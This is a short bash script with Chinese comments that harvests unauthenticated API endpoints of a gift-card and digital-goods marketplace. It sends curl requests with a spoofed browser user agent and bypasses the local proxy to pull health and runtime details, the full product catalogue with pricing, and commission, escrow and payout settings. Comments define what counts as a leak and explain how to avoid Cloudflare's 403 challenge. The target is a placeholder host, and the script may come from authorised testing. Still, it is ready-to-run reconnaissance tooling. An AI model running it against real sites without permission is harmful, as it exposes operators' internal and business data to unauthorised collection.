#!/usr/bin/env bash
# 礼品卡/数字商品商城自研 /api/* 无鉴权只读面收割
# 用法: TARGET=https://target130.example.com bash health-mall-info.sh
# 前置: 桌面浏览器 UA + Accept: application/json + Referer；本机有代理时 --noproxy '*' 直连
set -u
TARGET="${TARGET:-https://target130.example.com}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.143 Safari/537.36'
C="curl -sk --noproxy '*' -H \"User-Agent: $UA\" -H 'Accept: application/json'"

echo "[1] /api/health (泄露 db / migrations / uptimeSeconds)"
eval $C "'$TARGET/api/health'"; echo
# 计算重启时刻: uptimeSeconds 越大越早部署

echo "[2] /api/products?pageSize=100 (全量商品目录与定价)"
eval $C -H \"Referer: $TARGET/\" "'$TARGET/api/products?pageSize=100'" | head -c 800; echo

echo "[3] /api/marketplace-info (佣金/托管/退款/最小提现等结算参数)"
eval $C "'$TARGET/api/marketplace-info'"; echo

# 判据速查:
# - health 200 且含 uptimeSeconds/db/migrations => 未鉴权泄露运行态(应 401 或仅 status:ok)
# - products 200 且 total 存在 => 目录全量匿名可枚举
# - marketplace-info 200 且含 commissionPct/minPayoutUsdt/autoRefundHours => 结算风控参数匿名可读
# 常见失败: 默认/空 UA -> Cloudflare 403 挑战页; 走本地代理 -> 拿回 SPA index.html(需 --noproxy 或 --resolve)
